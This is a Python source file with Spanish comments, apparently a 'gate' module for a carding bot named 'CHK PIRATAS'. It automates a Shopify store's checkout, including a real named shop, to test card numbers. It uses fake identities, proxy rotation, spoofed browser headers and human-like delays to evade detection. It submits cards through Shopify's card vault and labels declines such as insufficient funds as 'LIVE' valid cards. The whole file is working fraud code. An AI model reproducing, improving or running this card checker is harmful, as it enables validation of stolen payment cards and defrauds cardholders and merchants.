"""
Gate de Shopify — CHK PIRATAS  [requests + asyncio.to_thread]
Flujo (One-Page Checkout — Shopify Payments):
  1. GET  {site_url}                           → warm-up + cookies iniciales
  2. POST {site_url}/cart/add.js               → añadir producto al carrito
  3. GET  {site_url}/checkout                  → obtener checkout URL + token + sesión
  4. POST checkout form                        → enviar contacto + dirección de envío
  5. POST deposit.us.shopifycs.com/sessions    → tokenizar tarjeta → session_id
  6. POST checkout form (pago)                 → enviar pago con session_id → resultado

Configuración requerida en .env:
  SHOPIFY_ENABLED=true
  SHOPIFY_SITE_URL=https://aroadedales.com          (dominio de la tienda)
  SHOPIFY_VARIANT_ID=55623583531381                  (variant_id del producto barato)
  SHOPIFY_COUNTRY_CODE=ES                            (código de país ISO)
  SHOPIFY_PROVINCE_CODE=AB                           (código de provincia/estado)

Migrado de httpx a requests.Session para mantener cookies vivas.
"""
import asyncio
import json
import random
import re
import time
import uuid
from typing import Optional
from urllib.parse import urlparse, urljoin

import requests

from app.core.config import settings
from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult
from app.utils.fakeid import generate_fake_identity

logger = get_logger("gates.shopify")

# ── Constantes ──────────────────────────────────────────────────────────────
CARD_VAULT_URL = "https://deposit.us.shopifycs.com/sessions"
SEC_CH_UA      = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
]


# ── Headers helpers ─────────────────────────────────────────────────────────
def _nav_headers(ua: str, referer: str) -> dict:
    """Headers para navegación estándar (GET de páginas HTML)."""
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "es-ES,es;q=0.9,en;q=0.7",
        "cache-control": "max-age=0",
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "sec-fetch-user": "?1",
        "upgrade-insecure-requests": "1",
        "user-agent": ua,
        "referer": referer,
    }


def _ajax_headers(ua: str, referer: str, origin: str) -> dict:
    """Headers para peticiones AJAX/JSON (cart/add.js, etc.)."""
    return {
        "accept": "application/json, text/javascript, */*; q=0.01",
        "accept-language": "es-ES,es;q=0.9,en;q=0.7",
        "content-type": "application/json",
        "origin": origin,
        "referer": referer,
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": ua,
        "x-requested-with": "XMLHttpRequest",
    }


def _vault_headers(ua: str) -> dict:
    """Headers para el endpoint de tokenización de tarjetas (card vault)."""
    return {
        "accept": "application/json",
        "accept-language": "es-ES,es;q=0.9,en;q=0.7",
        "content-type": "application/json",
        "origin": "https://checkout.shopifycs.com",
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": ua,
    }


# ── Extractores ─────────────────────────────────────────────────────────────
def _extract_checkout_url(response: requests.Response) -> Optional[str]:
    """Extrae la URL final del checkout después de los redirects."""
    final_url = response.url
    if "/checkouts/" in final_url:
        return final_url
    # Buscar en el HTML por si hay un redirect via meta o JS
    m = re.search(r'href=["\']([^"\']*?/checkouts/[^"\']+)["\']', response.text)
    if m:
        return m.group(1)
    return None


def _extract_checkout_token(checkout_url: str) -> Optional[str]:
    """
    Extrae el checkout token de la URL.
    Formato: /checkouts/cn/{token}/{locale}
    """
    m = re.search(r'/checkouts/cn/([^/]+)/', checkout_url)
    if m:
        return m.group(1)
    # Formato legacy: /checkouts/{token}
    m = re.search(r'/checkouts/([a-f0-9]{32,})', checkout_url)
    if m:
        return m.group(1)
    return None


def _extract_authenticity_token(html: str) -> Optional[str]:
    """Extrae el authenticity_token del formulario de checkout."""
    patterns = [
        r'name=["\']authenticity_token["\'].*?value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'].*?name=["\']authenticity_token["\']',
        r'"authenticity_token"\s*:\s*"([^"]+)"',
    ]
    for p in patterns:
        m = re.search(p, html, re.DOTALL)
        if m:
            return m.group(1)
    return None


def _extract_session_token(html: str) -> Optional[str]:
    """Extrae el session token serializado de las meta tags del checkout."""
    m = re.search(r'name=["\']serialized-sessionToken["\'].*?content=["\']\\?"?([^"\'\\]+)', html)
    if m:
        return m.group(1)
    m = re.search(r'"sessionToken"\s*:\s*"([^"]+)"', html)
    if m:
        return m.group(1)
    return None


def _extract_checkout_data(html: str) -> dict:
    """
    Extrae datos clave del HTML del checkout:
    - shop_id, checkout_token, session_token, locale, etc.
    """
    data = {}

    # Shop ID
    m = re.search(r'"shopId"\s*:\s*"(\d+)"', html)
    if m:
        data["shop_id"] = m.group(1)

    # Checkout session identifier
    m = re.search(r'"checkoutSessionIdentifier"\s*:\s*"([^"]+)"', html)
    if m:
        data["checkout_session_id"] = m.group(1)

    # Source token
    m = re.search(r'serialized-sourceToken["\'].*?content=["\']\\?"?([^"\'\\]+)', html)
    if m:
        data["source_token"] = m.group(1)

    # Checkout layout
    m = re.search(r'serialized-checkoutLayout["\'].*?content=["\']\\?"?([^"\'\\]+)', html)
    if m:
        data["layout"] = m.group(1)

    # API Client ID
    m = re.search(r'serialized-apiClientId["\'].*?content=["\']\\?"?(\d+)', html)
    if m:
        data["api_client_id"] = m.group(1)

    return data


def _extract_shipping_rate(html: str) -> Optional[str]:
    """Extrae el ID del método de envío disponible."""
    # Buscar shipping rate handles
    patterns = [
        r'data-shipping-method=["\']([^"\']+)["\']',
        r'"handle"\s*:\s*"([^"]+shipping[^"]*)"',
        r'name=["\']checkout\[shipping_rate\]\[id\]["\'].*?value=["\']([^"\']+)["\']',
        r'"shippingRateHandle"\s*:\s*"([^"]+)"',
    ]
    for p in patterns:
        m = re.search(p, html, re.IGNORECASE)
        if m:
            return m.group(1)
    return None


# ── Clasificación de respuestas ─────────────────────────────────────────────
# Códigos que indican que la tarjeta es LIVE (válida pero rechazada por fondos, etc.)
LIVE_CODES = {
    "insufficient_funds", "incorrect_cvc", "card_velocity_exceeded",
    "transaction_not_allowed", "card_not_supported", "currency_not_supported",
    "do_not_honor", "pickup_card", "restricted_card", "security_violation",
    "service_not_allowed", "exceeds_withdrawal_amount_limit",
}

# Mensajes que indican tarjeta LIVE
LIVE_MESSAGES = [
    "insufficient funds", "do not honor", "transaction not allowed",
    "incorrect cvc", "security code is incorrect", "card velocity",
    "exceeds withdrawal", "pickup card", "restricted card",
    "not sufficient", "fondos insuficientes", "no se pudo verificar",
]

# Mensajes que indican 3DS requerido
THREE_DS_MESSAGES = [
    "3d secure", "3ds", "authentication_required", "redirect_url",
    "three_d_secure", "sca_required",
]


def _classify_response(
    response_text: str,
    status_code: int,
    gate_name: str,
    cc_bin: str,
) -> CheckResult:
    """
    Clasifica la respuesta del checkout de Shopify en LIVE/DEAD/3DS/ERROR.
    Analiza tanto el HTML de error como posibles respuestas JSON.
    """
    raw = response_text[:500]
    text_lower = response_text.lower()

    # ── Verificar 3DS ────────────────────────────────────────────────────
    if any(kw in text_lower for kw in THREE_DS_MESSAGES):
        # Buscar redirect URL de 3DS
        m = re.search(r'"redirect_url"\s*:\s*"([^"]+3ds[^"]*)"', response_text, re.IGNORECASE)
        redirect = m.group(1) if m else ""
        return CheckResult(
            status="3DS",
            message=f"3D Secure requerido{' → ' + redirect[:80] if redirect else ''}",
            gate_name=gate_name,
            response_raw=raw,
            cc_bin=cc_bin,
        )

    # ── Verificar aprobada ───────────────────────────────────────────────
    if any(kw in text_lower for kw in ["thank you", "order confirmed", "gracias por",
                                        "pedido confirmado", "order-confirmation",
                                        '"status":"success"', "transaction approved"]):
        return CheckResult(
            status="LIVE",
            message="Approved — Pedido procesado exitosamente.",
            gate_name=gate_name,
            response_raw=raw,
            cc_bin=cc_bin,
        )

    # ── Intentar parsear como JSON ───────────────────────────────────────
    try:
        # Buscar JSON embebido en la respuesta
        json_match = re.search(r'\{[^{}]*"error[^{}]*\}', response_text)
        if json_match:
            err_json = json.loads(json_match.group(0))
            error_code = err_json.get("code", err_json.get("error_code", ""))
            error_msg = err_json.get("message", err_json.get("error", ""))

            if error_code in LIVE_CODES:
                return CheckResult(
                    status="LIVE",
                    message=f"Válida | {error_code}: {error_msg}",
                    gate_name=gate_name,
                    response_raw=raw,
                    cc_bin=cc_bin,
                    error_code=error_code,
                )
    except (json.JSONDecodeError, AttributeError):
        pass

    # ── Verificar mensajes LIVE en texto plano ───────────────────────────
    for msg in LIVE_MESSAGES:
        if msg in text_lower:
            return CheckResult(
                status="LIVE",
                message=f"Válida | Detectado: {msg}",
                gate_name=gate_name,
                response_raw=raw,
                cc_bin=cc_bin,
            )

    # ── Verificar declined explícito ─────────────────────────────────────
    decline_patterns = [
        "card was declined", "card declined", "tarjeta rechazada",
        "tarjeta fue rechazada", "payment was declined", "pago rechazado",
        "your card number is incorrect", "número de tarjeta no es correcto",
        "invalid card", "tarjeta no válida", "card number is not valid",
    ]
    for pattern in decline_patterns:
        if pattern in text_lower:
            return CheckResult(
                status="DEAD",
                message=f"Rechazada | {pattern}",
                gate_name=gate_name,
                response_raw=raw,
                cc_bin=cc_bin,
            )

    # ── Error genérico de verificación (como el que vimos en aroadedales) ─
    if "no se pudo verificar" in text_lower or "could not be verified" in text_lower:
        return CheckResult(
            status="DEAD",
            message="Rechazada | No se pudo verificar los detalles de pago.",
            gate_name=gate_name,
            response_raw=raw,
            cc_bin=cc_bin,
        )

    # ── CAPTCHA detectado ────────────────────────────────────────────────
    if "captcha" in text_lower or "hcaptcha" in text_lower:
        return CheckResult(
            status="ERROR",
            message="CAPTCHA detectado — requiere resolución manual o servicio anti-captcha.",
            gate_name=gate_name,
            response_raw=raw,
            cc_bin=cc_bin,
            error_code="CAPTCHA",
        )

    # ── Fallback: si llegamos hasta aquí, clasificar por HTTP status ─────
    if status_code in (200, 202):
        return CheckResult(
            status="DEAD",
            message=f"Rechazada | HTTP {status_code} sin indicadores LIVE.",
            gate_name=gate_name,
            response_raw=raw,
            cc_bin=cc_bin,
        )

    return CheckResult(
        status="ERROR",
        message=f"Respuesta inesperada HTTP {status_code}.",
        gate_name=gate_name,
        response_raw=raw,
        cc_bin=cc_bin,
    )


# ─────────────────────────────────────────────────────────────────────────────
# Lógica sync (corre en thread via asyncio.to_thread)
# ─────────────────────────────────────────────────────────────────────────────

def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    """Lógica completa sync del checkout de Shopify."""
    gate_name    = "Shopify"
    site_url     = getattr(settings, "SHOPIFY_SITE_URL", "").strip().rstrip("/")
    variant_id   = getattr(settings, "SHOPIFY_VARIANT_ID", "").strip()
    country_code = getattr(settings, "SHOPIFY_COUNTRY_CODE", "ES").strip()
    province_code = getattr(settings, "SHOPIFY_PROVINCE_CODE", "AB").strip()

    if not site_url or not variant_id:
        return CheckResult(
            status="ERROR",
            message="Gate Shopify no configurado: falta SHOPIFY_SITE_URL o SHOPIFY_VARIANT_ID.",
            gate_name=gate_name,
            response_raw="",
            cc_bin=cc[:6],
        )

    ua       = random.choice(USER_AGENTS)
    year_str = year[-2:] if len(year) == 4 else year
    identity = generate_fake_identity(country_code.lower())
    email    = identity["email"]
    origin   = f"https://{urlparse(site_url).netloc}"

    session = requests.Session()
    session.headers.update({"user-agent": ua})

    # Inyectar proxy si hay disponibles
    proxy = None
    try:
        from app.services.proxy_manager import proxy_manager
        proxy = proxy_manager.inject(session)
    except Exception:
        pass

    proxy_success = True

    try:
        # ── PASO 1: GET Página principal (warm-up + cookies) ─────────────
        logger.debug("[Shopify] Paso 1: GET warm-up")
        r1 = session.get(
            site_url,
            headers=_nav_headers(ua, site_url),
            timeout=20,
            allow_redirects=True,
        )
        # Pequeña pausa para simular lectura humana
        time.sleep(random.uniform(1.5, 3.0))
        if r1.status_code != 200:
            proxy_success = False
            return CheckResult(
                status="ERROR",
                message=f"Warm-up falló: HTTP {r1.status_code}",
                gate_name=gate_name,
                response_raw=r1.text[:200],
                cc_bin=cc[:6],
            )
        logger.debug(f"[Shopify] Cookies iniciales: {list(session.cookies.keys())}")

        # ── PASO 2: POST /cart/add.js (añadir producto) ──────────────────
        logger.debug("[Shopify] Paso 2: POST /cart/add.js")
        cart_payload = {
            "id": int(variant_id),
            "quantity": 1,
        }
        # Añadir header de referer específico para el carrito
        cart_headers = _ajax_headers(ua, site_url, origin)
        cart_headers["referer"] = site_url
        
        r2 = session.post(
            f"{site_url}/cart/add.js",
            headers=cart_headers,
            json=cart_payload,
            timeout=20,
        )
        # Pausa antes de ir al checkout
        time.sleep(random.uniform(1.0, 2.5))
        if r2.status_code != 200:
            logger.warning(f"[Shopify] cart/add.js HTTP {r2.status_code}: {r2.text[:200]}")
            # Intentar limpiar carrito primero y reintentar
            session.post(f"{site_url}/cart/clear.js",
                         headers=_ajax_headers(ua, site_url, origin), timeout=10)
            r2 = session.post(
                f"{site_url}/cart/add.js",
                headers=_ajax_headers(ua, site_url, origin),
                json=cart_payload,
                timeout=20,
            )
            if r2.status_code != 200:
                proxy_success = False
                return CheckResult(
                    status="ERROR",
                    message=f"Add to cart falló: HTTP {r2.status_code}",
                    gate_name=gate_name,
                    response_raw=r2.text[:200],
                    cc_bin=cc[:6],
                )

        try:
            cart_data = r2.json()
            logger.debug(f"[Shopify] Producto añadido: {cart_data.get('title', 'N/A')} "
                         f"(variant: {cart_data.get('variant_id', 'N/A')})")
        except json.JSONDecodeError:
            pass

        # ── PASO 3: GET /checkout (obtener checkout URL + token) ─────────
        logger.debug("[Shopify] Paso 3: GET /checkout")
        r3 = session.get(
            f"{site_url}/checkout",
            headers=_nav_headers(ua, site_url),
            timeout=25,
            allow_redirects=True,
        )

        checkout_url = _extract_checkout_url(r3)
        if not checkout_url:
            proxy_success = False
            return CheckResult(
                status="ERROR",
                message="No se pudo obtener la URL del checkout.",
                gate_name=gate_name,
                response_raw=r3.text[:300],
                cc_bin=cc[:6],
            )

        checkout_token = _extract_checkout_token(checkout_url)
        checkout_data  = _extract_checkout_data(r3.text)
        auth_token     = _extract_authenticity_token(r3.text)

        logger.debug(f"[Shopify] Checkout URL: {checkout_url}")
        logger.debug(f"[Shopify] Checkout token: {checkout_token}")
        logger.debug(f"[Shopify] Shop ID: {checkout_data.get('shop_id', 'N/A')}")

        # ── PASO 4: POST Tokenizar tarjeta (card vault) ──────────────────
        logger.debug("[Shopify] Paso 4: POST card vault (tokenizar tarjeta)")
        vault_payload = {
            "credit_card": {
                "number": cc,
                "first_name": identity["first_name"],
                "last_name": identity["last_name"],
                "month": int(month),
                "year": int(f"20{year_str}" if len(year_str) == 2 else year_str),
                "verification_value": cvv,
            }
        }

        # El card vault es un servicio externo, NO usa las cookies de la tienda
        vault_headers = _vault_headers(ua)
        # El referer del vault suele ser la URL del checkout
        vault_headers["referer"] = checkout_url
        
        r4 = requests.post(
            CARD_VAULT_URL,
            headers=vault_headers,
            json=vault_payload,
            timeout=20,
        )

        if r4.status_code != 200:
            logger.warning(f"[Shopify] Card vault HTTP {r4.status_code}: {r4.text[:200]}")
            return CheckResult(
                status="ERROR",
                message=f"Card vault falló: HTTP {r4.status_code}",
                gate_name=gate_name,
                response_raw=r4.text[:300],
                cc_bin=cc[:6],
            )

        try:
            vault_json = r4.json()
            session_id = vault_json.get("id")
        except (json.JSONDecodeError, KeyError):
            session_id = None

        if not session_id:
            return CheckResult(
                status="ERROR",
                message="Card vault no devolvió session_id.",
                gate_name=gate_name,
                response_raw=r4.text[:300],
                cc_bin=cc[:6],
            )

        logger.debug(f"[Shopify] Session ID obtenido: {session_id[:30]}...")

        # ── PASO 5: Envío de Pago (One-Page Checkout) ──────────────────
        # En el One-Page Checkout, se envían los datos de contacto, envío y pago en una sola petición.
        logger.debug("[Shopify] Paso 5: POST One-Page Checkout (contacto + envío + pago)")
        phone_clean = re.sub(r'[^\d+]', '', identity["phone"])
        
        # Limpiar la URL del checkout de parámetros innecesarios para evitar el error 405
        clean_checkout_url = checkout_url.split('?')[0]
        
        one_page_data = {
            "authenticity_token": auth_token or "",
            "checkout[email]": email,
            "checkout[shipping_address][first_name]": identity["first_name"],
            "checkout[shipping_address][last_name]": identity["last_name"],
            "checkout[shipping_address][address1]": identity["address"],
            "checkout[shipping_address][address2]": "",
            "checkout[shipping_address][city]": identity["city"],
            "checkout[shipping_address][country]": country_code,
            "checkout[shipping_address][province]": province_code,
            "checkout[shipping_address][zip]": identity["zip_code"],
            "checkout[shipping_address][phone]": phone_clean,
            "checkout[billing_address][first_name]": identity["first_name"],
            "checkout[billing_address][last_name]": identity["last_name"],
            "checkout[billing_address][address1]": identity["address"],
            "checkout[billing_address][address2]": "",
            "checkout[billing_address][city]": identity["city"],
            "checkout[billing_address][country]": country_code,
            "checkout[billing_address][province]": province_code,
            "checkout[billing_address][zip]": identity["zip_code"],
            "checkout[billing_address][phone]": phone_clean,
            "checkout[payment_gateway]": "shopify_payments",
            "checkout[credit_card][vault]": "shopify_payments",
            "s": session_id,
            "checkout[client_details][browser_width]": str(random.randint(1200, 1920)),
            "checkout[client_details][browser_height]": str(random.randint(700, 1080)),
            "checkout[client_details][javascript_enabled]": "1",
            "complete": "1",
        }

        r7 = session.post(
            clean_checkout_url,
            headers=_nav_headers(ua, checkout_url),
            data=one_page_data,
            timeout=35,
        )

        # ── PASO 8: Analizar resultado ───────────────────────────────────
        result = _classify_response(r7.text, r7.status_code, gate_name, cc[:6])
        logger.info(f"[Shopify] Resultado: {result.status} — {result.message}")
        return result

    except requests.exceptions.Timeout:
        proxy_success = False
        return CheckResult(
            status="ERROR",
            message="Connection timeout.",
            gate_name=gate_name,
            response_raw="Timeout",
            cc_bin=cc[:6],
        )
    except requests.exceptions.RequestException as e:
        proxy_success = False
        return CheckResult(
            status="ERROR",
            message=f"Network error: {str(e)[:100]}",
            gate_name=gate_name,
            response_raw=str(e),
            cc_bin=cc[:6],
        )
    except Exception as e:
        proxy_success = False
        logger.exception(f"[Shopify] Error inesperado: {e}")
        return CheckResult(
            status="ERROR",
            message=f"{type(e).__name__}: {str(e)[:80]}",
            gate_name=gate_name,
            response_raw=str(e),
            cc_bin=cc[:6],
        )
    finally:
        # Reportar resultado al proxy manager
        if proxy is not None:
            try:
                from app.services.proxy_manager import proxy_manager
                if proxy_success:
                    proxy_manager.mark_success(proxy)
                else:
                    proxy_manager.mark_failure(proxy)
            except Exception:
                pass

        # Limpiar carrito para la próxima ejecución
        try:
            session.post(
                f"{site_url}/cart/clear.js",
                headers=_ajax_headers(ua, site_url, origin),
                timeout=5,
            )
        except Exception:
            pass


# ─────────────────────────────────────────────────────────────────────────────
# Clase del Gate
# ─────────────────────────────────────────────────────────────────────────────

class ShopifyGate(BaseGate):
    """Gate de Shopify — Checkout directo con tokenización via card vault."""

    @property
    def name(self) -> str:
        return "Shopify"

    @property
    def command(self) -> str:
        return "sp"

    @property
    def aliases(self) -> list[str]:
        return ["shopify", "shop"]

    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)
